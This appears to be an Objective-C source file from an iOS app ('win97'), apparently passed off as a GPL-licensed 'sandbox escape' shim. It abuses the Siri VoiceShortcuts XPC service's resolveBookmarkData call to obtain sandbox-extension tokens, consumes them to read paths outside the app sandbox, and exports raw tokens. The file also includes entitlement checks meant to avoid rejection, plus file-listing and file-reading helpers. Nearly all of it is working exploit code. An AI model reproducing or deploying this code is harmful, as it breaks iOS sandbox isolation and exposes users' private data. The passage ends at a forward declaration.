//
//  UniversalShim.m
//  win97
//
//  通用档沙箱逃逸垫层（GPL-3.0 上游实现，原样引入）。
//

/*
     通用档沙箱逃逸（iOS 15.0 - 27.3 RC）。
     基于 GPL-3.0 开源实现引入，遵循 GNU General Public License v3。

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import "UniversalShim.h"
#import <FileProvider/FileProvider.h>
#import <dlfcn.h>
#import <dirent.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <sys/mount.h>

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);
extern ssize_t fsgetpath(char *buf, size_t buflen, fsid_t *fsid, uint64_t objid);

@class FPSandboxingURLWrapper;

/// resolveBookmarkData: replies with THREE args (wrapper, bookmark, error). Matching the
/// exact signature matters — a bare (id) reply yields a misleading 4097/INTERRUPTED error.
@protocol HDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

@protocol HDFileProviderDaemon <NSObject>
- (void)getDomainsForProviderIdentifier:(NSString *)provider
                      completionHandler:(void (^)(NSString *providerIdentifier, NSArray *domains, NSError *error))completion;
- (void)addDomain:(id)domain forProviderIdentifier:(NSString *)provider
        byImportingDirectoryAtURL:(NSURL *)url nonWrappedURL:(NSURL *)nonWrappedURL
        userAllowedDBDrop:(BOOL)allowed knownFolders:(NSArray *)knownFolders
        completionHandler:(void (^)(NSString *domainIdentifier, NSError *error))completion;
- (void)removeDomain:(id)domain completionHandler:(void (^)(NSError *error))completion;
- (void)extendSandboxForFileURL:(NSURL *)url fromProviderID:(NSString *)provider
    toConsumerID:(NSString *)consumer completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, NSError *error))completion;
- (void)extendBookmarkForFileURL:(NSURL *)url toConsumerID:(NSString *)consumer
    options:(NSUInteger)options completionHandler:(void (^)(NSData *bookmark, NSError *error))completion;
- (void)extendBookmarkForItemID:(id)itemID consumerID:(NSString *)consumer
    completionHandler:(void (^)(NSString *bookmarkableString, NSError *error))completion;
- (void)documentURLFromItemID:(id)itemID creatingPlaceholderIfMissing:(BOOL)create
    ignoreAlternateContentsURL:(BOOL)ignore
    completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, FPSandboxingURLWrapper *alternate, NSError *error))completion;
@end

#pragma mark - logging

static void (^gLog)(NSString *) = nil;
static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;
// 本仓新增（照参考实现的写法）：连接被打断/作废后不能再复用，必须重建。
// 27.0.x 上直路书签被拒时连接会当场打断，死连接上的后续调用只会无回音。
static _Atomic(bool) gInterrupted = false;
static _Atomic(bool) gInvalidated = false;

void hd_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }

static BOOL ConnectionLost(void) {
    return atomic_load(&gInterrupted) || atomic_load(&gInvalidated);
}

static void L(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "[win97] %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"[win97] %@", line);
    if (gLog) gLog(line);
    // 落盘：每行同步追加到沙盒临时目录，串行写、尽力而为。
    // 闪退后重开 App，界面从这份文件读回「上次运行」的日志。
    // 每行落盘带时间戳（本地时区 MM-dd HH:mm:ss），分享导出的 txt 能对上日子。
    static NSLock *fileLock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        fileLock = [NSLock new];
    });
    // 时间戳格式器：独立 once 惰性建，多线程调用安全。
    static NSDateFormatter *tsFmt = nil;
    static dispatch_once_t tsOnce;
    dispatch_once(&tsOnce, ^{
        NSDateFormatter *f = [[NSDateFormatter alloc] init];
        f.dateFormat = @"MM-dd HH:mm:ss";
        tsFmt = f;
    });
    NSString *stamped = [NSString stringWithFormat:@"[%@] %@",
                         [tsFmt stringFromDate:[NSDate date]], line];
    [fileLock lock];
    @try {
        NSString *path = [NSTemporaryDirectory() stringByAppendingPathComponent:@"helper-log.txt"];
        NSFileHandle *fh = [NSFileHandle fileHandleForWritingAtPath:path];
        if (!fh) {
            [stamped dataUsingEncoding:NSUTF8StringEncoding]
                ? [stamped writeToFile:path atomically:YES] : nil;
            fh = [NSFileHandle fileHandleForWritingAtPath:path];
        }
        if (fh) {
            [fh seekToEndOfFile];
            NSData *d = [stamped dataUsingEncoding:NSUTF8StringEncoding];
            if (d) { [fh writeData:d]; [fh writeData:[@"\n" dataUsingEncoding:NSUTF8StringEncoding]]; }
            [fh closeFile];
        }
    } @catch (NSException *ex) { /* 落盘失败不影响主流程 */ }
    @finally { [fileLock unlock]; }
}

static NSString *NormalizedPrivatePath(NSString *path) {
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : (path ?: @"");
}

#pragma mark - read-only filesystem primitives

static NSString *ModeString(mode_t m) {
    char s[11];
    switch (m & S_IFMT) {
        case S_IFDIR:  s[0] = 'd'; break;
        case S_IFLNK:  s[0] = 'l'; break;
        case S_IFREG:  s[0] = '-'; break;
        case S_IFSOCK: s[0] = 's'; break;
        case S_IFIFO:  s[0] = 'p'; break;
        case S_IFCHR:  s[0] = 'c'; break;
        case S_IFBLK:  s[0] = 'b'; break;
        default:       s[0] = '?'; break;
    }
    const char *rwx = "rwxrwxrwx";
    for (int i = 0; i < 9; i++) s[i + 1] = (m & (1 << (8 - i))) ? rwx[i] : '-';
    if (m & S_ISUID) s[3] = (m & S_IXUSR) ? 's' : 'S';
    if (m & S_ISGID) s[6] = (m & S_IXGRP) ? 's' : 'S';
    if (m & S_ISVTX) s[9] = (m & S_IXOTH) ? 't' : 'T';
    s[10] = 0;
    return @(s);
}

/// Counts entries without keeping them. -1 means opendir failed; errno is left set.
static int CountEntries(const char *p) {
    DIR *d = opendir(p);
    if (!d) return -1;
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        n++;
    }
    closedir(d);
    return n;
}

/// Used by hd_status; `count` adds the opendir walk.
static NSDictionary *StatusCommon(NSString *path, BOOL count) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"exists": @NO, @"errnoValue": @(EINVAL), @"isDir": @NO,
                      @"readable": @NO, @"writable": @NO, @"listable": @NO,
                      @"entryCount": @(-1) };
    struct stat st;
    BOOL exists = (lstat(p, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) {
            struct stat ts;
            if (stat(p, &ts) == 0) isDir = S_ISDIR(ts.st_mode);
        }
    }
    BOOL readable = (access(p, R_OK) == 0);
    BOOL writable = (access(p, W_OK) == 0);   // permission query only; writes nothing
    int n = count && isDir ? CountEntries(p) : -1;
    return @{ @"exists": @(exists), @"errnoValue": @(le), @"isDir": @(isDir),
              @"readable": @(readable), @"writable": @(writable),
              @"listable": @(count ? (n >= 0) : (readable && isDir)),
              @"entryCount": @(n),
              @"size": @(exists ? (unsigned long long)st.st_size : 0),
              @"modeString": exists ? ModeString(st.st_mode) : @"?????????",
              @"uid": @(exists ? st.st_uid : 0),
              @"gid": @(exists ? st.st_gid : 0),
              @"mtime": @(exists ? (double)st.st_mtimespec.tv_sec : 0) };
}

NSDictionary *hd_status(NSString *path) { return StatusCommon(path, YES); }

NSDictionary *hd_list(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    DIR *d = p ? opendir(p) : NULL;
    if (!d) {
        int e = p ? errno : EINVAL;
        return @{ @"ok": @NO, @"errnoValue": @(e), @"entries": @[] };
    }
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    int readError = 0;
    NSUInteger skippedNames = 0;
    for (;;) {
        errno = 0;
        e = readdir(d);
        if (!e) {
            readError = errno;
            break;
        }
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *name = @(e->d_name);
        if (!name) {
            skippedNames++;
            continue;
        }
        NSString *full = [path isEqualToString:@"/"]
            ? [@"/" stringByAppendingString:name]
            : [path stringByAppendingPathComponent:name];
        const char *fp = full.fileSystemRepresentation;

        struct stat st;
        BOOL haveStat = (fp && lstat(fp, &st) == 0);
        BOOL isLink = haveStat && S_ISLNK(st.st_mode);
        BOOL isDir  = haveStat && S_ISDIR(st.st_mode);
        NSString *linkTarget = nil;
        BOOL linkIsDir = NO;
        if (isLink) {
            char buf[PATH_MAX];
            ssize_t n = readlink(fp, buf, sizeof(buf) - 1);
            if (n > 0) { buf[n] = 0; linkTarget = @(buf); }
            struct stat ts;
            if (stat(fp, &ts) == 0) linkIsDir = S_ISDIR(ts.st_mode);
        }
        [out addObject:@{
            @"name": name,
            @"path": full,
            @"isDir": @(isDir),
            @"isLink": @(isLink),
            @"linkTarget": linkTarget ?: @"",
            @"linkIsDir": @(linkIsDir),
            @"size": @(haveStat ? (unsigned long long)st.st_size : 0),
            @"mode": @(haveStat ? st.st_mode : 0),
            @"modeString": haveStat ? ModeString(st.st_mode) : @"?????????",
            @"uid": @(haveStat ? st.st_uid : 0),
            @"gid": @(haveStat ? st.st_gid : 0),
            @"mtime": @(haveStat ? (double)st.st_mtimespec.tv_sec : 0),
            @"readable": @(fp && access(fp, R_OK) == 0),
            @"writable": @(fp && access(fp, W_OK) == 0),
            @"statted": @(haveStat),
        }];
    }
    closedir(d);
    if (readError)
        return @{ @"ok": @NO, @"complete": @NO, @"errnoValue": @(readError),
                  @"skippedNames": @(skippedNames), @"entries": out };
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        BOOL da = [a[@"isDir"] boolValue] || [a[@"linkIsDir"] boolValue];
        BOOL db = [b[@"isDir"] boolValue] || [b[@"linkIsDir"] boolValue];
        if (da != db) return da ? NSOrderedAscending : NSOrderedDescending;
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];
    return @{ @"ok": @YES, @"complete": @(skippedNames == 0),
              @"skippedNames": @(skippedNames), @"errnoValue": @0, @"entries": out };
}

NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes) {
    const char *p = path.fileSystemRepresentation;
    int fd = p ? open(p, O_RDONLY) : -1;
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(p ? errno : EINVAL), @"size": @0 };
    struct stat st;
    unsigned long long size = (fstat(fd, &st) == 0) ? (unsigned long long)st.st_size : 0;
    if (offset && lseek(fd, (off_t)offset, SEEK_SET) < 0) {
        int e = errno; close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    }
    NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)maxBytes];
    ssize_t got = read(fd, buf.mutableBytes, (size_t)maxBytes);
    int e = (got < 0) ? errno : 0;
    close(fd);
    if (got < 0) return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    [buf setLength:(NSUInteger)got];
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(size), @"data": buf };
}

#pragma mark - the bug

static NSString *TokenPreview(NSData *token) {
    NSMutableString *s = [NSMutableString string];
    const unsigned char *b = token.bytes;
    for (NSUInteger i = 0; i < MIN(token.length, (NSUInteger)320); i++) {
        if (b[i] >= 0x20 && b[i] < 0x7f) [s appendFormat:@"%c", b[i]];
        else [s appendFormat:@"\\x%02x", b[i]];
    }
    return s;
}

/// Reads the issued extension class straight out of the token. read-write is
/// checked FIRST because "read" is a prefix of "read-write".
static NSString *TokenClass(NSData *token) {
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!s) {
        NSMutableString *m = [NSMutableString string];
        const unsigned char *b = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++)
            [m appendFormat:@"%c", (b[i] >= 0x20 && b[i] < 0x7f) ? b[i] : '.'];
        s = m;
    }
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([s containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        L(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, h ? "ok" : dlerror());
    }
}

static NSLock *ConnectLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

// 本仓新增（写法照参考实现，GPL-3.0 同源）：读运行进程的实际签名权限。
// 全能签等重签工具会把证书的全部权限塞进 App，entitlements 文件里删了
// 也没用，所以必须在运行时查真实签名。iOS 27.0.x 的 siriactionsd 按客户端
// 签名核权限：没有 com.apple.developer.siri 时 gated 控制调用直接被拒
// （4097/INTERRUPTED），还会把连接打断，连累后面的 resolveBookmarkData。
NSDictionary *hd_signing_info(void) {
    NSMutableDictionary *info = [NSMutableDictionary dictionary];

    void *security = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW);
    CFTypeRef (*createFromSelf)(CFAllocatorRef) =
        security ? (CFTypeRef (*)(CFAllocatorRef))dlsym(security, "SecTaskCreateFromSelf") : NULL;
    CFTypeRef (*copyValue)(CFTypeRef, CFStringRef, CFTypeRef *) =
        security ? (CFTypeRef (*)(CFTypeRef, CFStringRef, CFTypeRef *))dlsym(security,
            "SecTaskCopyValueForEntitlement") : NULL;

    NSString *siri = @"unknown";
    NSString *team = @"";
    NSString *appID = @"";
    if (createFromSelf && copyValue) {
        CFTypeRef task = createFromSelf(kCFAllocatorDefault);
        if (task) {
            CFTypeRef siriValue = copyValue(task, CFSTR("com.apple.developer.siri"), NULL);
            if (!siriValue) {
                siri = @"absent";
            } else {
                BOOL enabled = YES;
                if ([(__bridge id)siriValue isKindOfClass:[NSNumber class]])
                    enabled = [(__bridge id)siriValue boolValue];
                siri = enabled ? @"present" : @"absent";
                CFRelease(siriValue);
            }

            CFTypeRef teamValue = copyValue(task, CFSTR("com.apple.developer.team-identifier"), NULL);
            if (teamValue) {
                if ([(__bridge id)teamValue isKindOfClass:[NSString class]])
                    team = [NSString stringWithString:(__bridge NSString *)teamValue];
                CFRelease(teamValue);
            }

            CFTypeRef appValue = copyValue(task, CFSTR("application-identifier"), NULL);
            if (appValue) {
                if ([(__bridge id)appValue isKindOfClass:[NSString class]])
                    appID = [NSString stringWithString:(__bridge NSString *)appValue];
                CFRelease(appValue);
            }
            CFRelease(task);
        }
    }

    // 描述文件是 CMS 包，里面的 plist 载荷是明文，字节搜索足以判断有没有 Siri 权限。
    NSString *profilePath = [[[NSBundle mainBundle] bundlePath]
        stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSData *profile = [NSData dataWithContentsOfFile:profilePath];
    BOOL profileHasSiri = NO;
    if (profile.length) {
        NSData *needle = [@"com.apple.developer.siri" dataUsingEncoding:NSUTF8StringEncoding];
        profileHasSiri = [profile rangeOfData:needle options:0
                                       range:NSMakeRange(0, profile.length)].location != NSNotFound;
    }

    // siriactionsd 还会核客户端的 application-identifier：签名里的 app id
    // 属于别的 App 时，第一条消息就被拒（4097），看起来像权限问题。
    NSString *bundleID = [[NSBundle mainBundle] bundleIdentifier] ?: @"";
    BOOL bundleMismatch = appID.length > 0 && bundleID.length > 0 &&
        ![appID hasSuffix:[@"." stringByAppendingString:bundleID]];

    info[@"siriEntitlement"] = siri;
    info[@"teamIdentifier"] = team;
    info[@"applicationIdentifier"] = appID;
    info[@"bundleMismatch"] = @(bundleMismatch);
    info[@"profilePresent"] = @(profile.length > 0);
    info[@"profileHasSiri"] = @(profileHasSiri);
    info[@"summary"] = [NSString stringWithFormat:@"siri=%@ team=%@ appid=%@ bundleMatch=%@ profile=%@ siriInProfile=%@",
        siri, team.length ? team : @"-", appID.length ? appID : @"-",
        bundleMismatch ? @"NO" : @"yes",
        profile.length ? @"yes" : @"no", profileHasSiri ? @"yes" : @"no"];
    return info;
}

NSDictionary *hd_connect(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    NSLock *lock = ConnectLock();
    [lock lock];
    // Already connected: hand back the live proxy instead of building a second
    // connection over the globals the first proxy still points at. Two concurrent
    // connects previously released gConn underneath an in-flight proxy and trapped.
    if (gProxy && gConn) {
        [lock unlock];
        L(@"hd_connect: reusing the live connection");
        return @{ @"ok": @YES, @"protocolReal": @(NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil),
                  @"control": @"reused", @"shortcutCount": @(-1) };
    }
    LoadFrameworks();

    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) { [lock unlock]; return @{ @"ok": @NO, @"error": @"NSXPCConnection absent" }; }
    gConn = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                  withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                  withObject:nil];
    if (!gConn) { [lock unlock]; return @{ @"ok": @NO, @"error": @"could not create NSXPCConnection" }; }

    // Build the interface from the daemon's REAL protocol so the wire signature
    // cannot be mine to get wrong; fall back to the local declaration only if the
    // framework did not load.
    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *iface = real
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    L(real ? @"interface built from REAL VCVoiceShortcutManagerXPCInterface"
           : @"WARNING: real protocol absent, using local declaration");
    [gConn setRemoteObjectInterface:iface];
    [gConn setInterruptionHandler:^{
        atomic_store(&gInterrupted, true);
        L(@"!! INTERRUPTED");
    }];
    [gConn setInvalidationHandler:^{
        atomic_store(&gInvalidated, true);
        L(@"!! INVALIDATED");
    }];
    [gConn resume];
    atomic_store(&gInterrupted, false);
    atomic_store(&gInvalidated, false);
    L(@"xpc_connect com.apple.siri.VoiceShortcuts.xpc -> resumed");

    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        L(@"proxy error: %@ %ld %@", e.domain, (long)e.code, e.localizedDescription);
        // 消息没送达，连接不可信：标记作废，让下一次调用重建而不是复用。
        atomic_store(&gInvalidated, true);
    }];

    // 本仓新增：签名里没有 Siri 权限时，CONTROL getVoiceShortcuts 这类 gated
    // 调用会被 siriactionsd 直接拒（4097/INTERRUPTED），还会把连接打断，
    // 连累后面 ungated 的 resolveBookmarkData。照参考实现的路子跳过
    // 控制调用，让第一条真正的 resolve 决定连接是否可用。
    NSDictionary *signing = hd_signing_info();
    L(@"signing: %@", signing[@"summary"]);
    if ([signing[@"siriEntitlement"] isEqualToString:@"absent"]) {
        [lock unlock];
        return @{ @"ok": @YES, @"protocolReal": @(real != nil),
                  @"control": @"skipped (siri absent)",
                  @"shortcutCount": @(-1) };
    }

    // Harness control first. If this does not reply, nothing below it means anything.
    __block NSNumber *count = nil;
    __block NSString *cerr = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy getVoiceShortcutsWithCompletion:^(NSArray *shortcuts, NSError *error) {
        if (shortcuts) count = @(shortcuts.count);
        if (error) cerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0;
    if (timedOut) {
        L(@"CONTROL getVoiceShortcuts -> NO REPLY within 8s");
        [lock unlock];
        return @{ @"ok": @NO, @"protocolReal": @(real != nil),
                  @"control": @"no reply within 8s",
                  @"error": @"harness control did not reply" };
    }
    L(@"CONTROL getVoiceShortcuts -> count=%@ error=%@", count ?: @"nil", cerr ?: @"none");
    [lock unlock];
    return @{ @"ok": @YES, @"protocolReal": @(real != nil),
              @"control": count ? [NSString stringWithFormat:@"%@ shortcuts", count] : (cerr ?: @"replied"),
              @"shortcutCount": count ?: @(-1) };
}

// 本仓新增（非上游）：丢弃现有连接，让下一次 hd_connect 从头重建。
// 用途：harness control 超时后，复用路径会把死连接当健康连接报 ok，
// 必须先重置再重试才有意义。漏洞逻辑一行未动。
void hd_reset_connection(void) {
    NSLock *lock = ConnectLock();
    [lock lock];
    gProxy = nil;
    gConn = nil;
    atomic_store(&gInterrupted, false);
    atomic_store(&gInvalidated, false);
    [lock unlock];
    L(@"connection reset by request");
}

// 本仓新增（照参考实现的写法）：连接断亡后先重建，再发下一条消息。
static void ReconnectIfLost(void) {
    if (!ConnectionLost()) return;
    L(@"connection was interrupted/invalidated — rebuilding before the next call");
    hd_reset_connection();
    hd_connect();
}

NSDictionary *hd_grant(NSString *path) {
    // 照参考实现：死连接不复用，先重建再发消息。
    ReconnectIfLost();
    if (!gProxy) {
        NSDictionary *c = hd_connect();
        if (![c[@"ok"] boolValue])
            return @{ @"ok": @NO, @"stage": @"connect", @"tokenClass": @"none",
                      @"tokenBytes": @0, @"handle": @(-1),
                      @"error": c[@"error"] ?: @"connect failed" };
    }

    NSDictionary *before = hd_status(path);
    L(@"grant %@", path);
    L(@"  BEFORE exists=%@ readable=%@ writable=%@ listable=%@ entries=%@ errno=%@",
      before[@"exists"], before[@"readable"], before[@"writable"],
      before[@"listable"], before[@"entryCount"], before[@"errnoValue"]);

    // bookmarkDataWithOptions: fails (NSCocoaError 260) for a path that cannot be
    // lstat'd, so such a path cannot be probed this way at all. errno=2 in the
    // pre-state means UNTESTED, not denied.
    if (![before[@"exists"] boolValue]) {
        L(@"  cannot lstat (errno=%@) -> UNTESTED, bookmark cannot be built", before[@"errnoValue"]);
        return @{ @"ok": @NO, @"stage": @"lstat", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"lstat failed, errno=%@ — UNTESTED, not denied",
                             before[@"errnoValue"]] };
    }

    NSError *bmErr = nil;
    NSURL *target = [NSURL fileURLWithPath:path];
    NSData *bm = [target bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil
                                   relativeToURL:nil error:&bmErr];
    if (!bm.length) {
        L(@"  bookmarkDataWithOptions failed: %@ %ld", bmErr.domain, (long)bmErr.code);
        return @{ @"ok": @NO, @"stage": @"bookmark", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"%@ %ld — UNTESTED, not denied",
                             bmErr.domain, (long)bmErr.code] };
    }
    L(@"  bookmark built: %lu B", (unsigned long)bm.length);

    __block NSData *scope = nil;
    __block NSString *resolved = nil;
    __block NSString *xerr = nil;
    __block NSString *wrapperClass = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *bookmark, NSError *error) {
        id wo = (id)w;
        if (wo) {
            wrapperClass = NSStringFromClass([wo class]);
            @try {
                scope = [wo valueForKey:@"scope"];
                resolved = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) {
                xerr = [NSString stringWithFormat:@"KVC on wrapper: %@", ex.reason];
            }
        }
        if (error) xerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0) {
        L(@"  resolveBookmarkData -> NO REPLY within 8s");
        return @{ @"ok": @NO, @"stage": @"timeout", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": @"no reply within 8s" };
    }
    L(@"  resolveBookmarkData -> wrapper=%@ url=%@ scope=%luB error=%@",
      wrapperClass ?: @"nil", resolved ?: @"nil", (unsigned long)scope.length, xerr ?: @"none");

    if (!scope.length) {
        // Only NSPOSIXErrorDomain 1 back from the daemon is a real denial.
        return @{ @"ok": @NO, @"stage": @"no-token", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before,
                  @"after": hd_status(path),
                  @"resolvedPath": resolved ?: @"",
                  @"error": xerr ?: @"no scope token in reply" };
    }

    NSString *cls = TokenClass(scope);
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    int64_t handle = sandbox_extension_consume((const char *)z.bytes);
    L(@"  token class=%@ (%lu B), sandbox_extension_consume -> %lld", cls, (unsigned long)scope.length, handle);

    NSDictionary *after = hd_status(path);
    L(@"  AFTER  readable=%@ writable=%@ listable=%@ entries=%@",
      after[@"readable"], after[@"writable"], after[@"listable"], after[@"entryCount"]);

    BOOL gainedRead = (![before[@"listable"] boolValue] && [after[@"listable"] boolValue]) ||
                      (![before[@"readable"] boolValue] && [after[@"readable"] boolValue]);
    L(@"  >>> %@", gainedRead ? @"NEW ACCESS (was denied before the grant)"
                              : @"already accessible before the grant — not a new win");

    return @{ @"ok": @(handle > 0 || [after[@"listable"] boolValue] || [after[@"readable"] boolValue]),
              @"stage": @"done",
              @"resolvedPath": resolved ?: path,
              @"tokenClass": cls,
              @"tokenBytes": @(scope.length),
              @"handle": @(handle),
              @"gainedAccess": @(gainedRead),
              @"tokenPreview": TokenPreview(scope),
              @"before": before,
              @"after": after };
}




NSDictionary *hd_identity(void) {
    struct utsname u;
    uname(&u);
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSString *build = @"";
    size_t len = 0;
    if (sysctlbyname("kern.osversion", NULL, &len, NULL, 0) == 0 && len) {
        char *b = malloc(len);
        if (b && sysctlbyname("kern.osversion", b, &len, NULL, 0) == 0) build = @(b);
        free(b);
    }
    return @{
        @"machine": @(u.machine),
        @"os": [NSString stringWithFormat:@"%ld.%ld.%ld", (long)v.majorVersion,
                (long)v.minorVersion, (long)v.patchVersion],
        @"build": build,
        @"bundleID": [NSBundle mainBundle].bundleIdentifier ?: @"",
        @"pid": @(getpid()),
        @"uid": @(getuid()),
    };
}

#pragma mark - synchronous bookmark resolution


/// One synchronous resolveBookmarkData: round trip against the live proxy.
static BOOL ResolveOnceTimeoutOnProxy(id proxy, NSData *bm, NSString **outURL, NSData **outScope,
                                       NSString **outErr, NSTimeInterval timeout) {
    if (!proxy) { if (outErr) *outErr = @"no proxy"; return NO; }
    __block NSString *url = nil, *err = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        id wo = (id)w;
        if (wo) {
            @try {
                scope = [wo valueForKey:@"scope"];
                url = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) { err = ex.reason; }
        }
        if (e) err = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code,
                      e.localizedDescription ?: @""];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outErr) *outErr = [NSString stringWithFormat:@"no reply within %.2fs", timeout];
        return NO;
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outErr) *outErr = err;
    return scope.length > 0;
}

static BOOL ResolveOnceTimeout(NSData *bm, NSString **outURL, NSData **outScope,
                               NSString **outErr, NSTimeInterval timeout) {
    return ResolveOnceTimeoutOnProxy(gProxy, bm, outURL, outScope, outErr, timeout);
}

static int64_t ConsumeScope(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0; [z appendBytes:&nul length:1];
    return sandbox_extension_consume((const char *)z.bytes);
}

static NSData *BookmarkFor(NSString *path, NSString **outErr) {
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                       includingResourceValuesForKeys:nil
                                                        relativeToURL:nil error:&e];
    if (!bm.length && outErr)
        *outErr = [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code];
    return bm;
}

#pragma mark - token export / import

/// 统一打包导出结果：令牌原样返回，全程不消费。
static NSDictionary *ExportResult(NSString *path, NSString *route, NSString *resolved, NSData *scope) {
    NSString *cls = TokenClass(scope);
    NSString *tok = [[NSString alloc] initWithData:scope encoding:NSASCIIStringEncoding];
    L(@"  [%@] token class=%@ (%lu B) — 不消费，原样导出", route, cls, (unsigned long)scope.length);
    return @{ @"ok": @YES, @"stage": @"done", @"route": route,
              @"resolvedPath": resolved ?: path,
              @"token": tok ?: @"", @"tokenClass": cls,
              @"tokenBytes": @(scope.length), @"tokenPreview": TokenPreview(scope) };
}

// 定义在文件后部，这里先声明给导出流程用。
static BOOL FPCarrier(NSData **outBM, NSString **outBlob, NSString **outDomain);
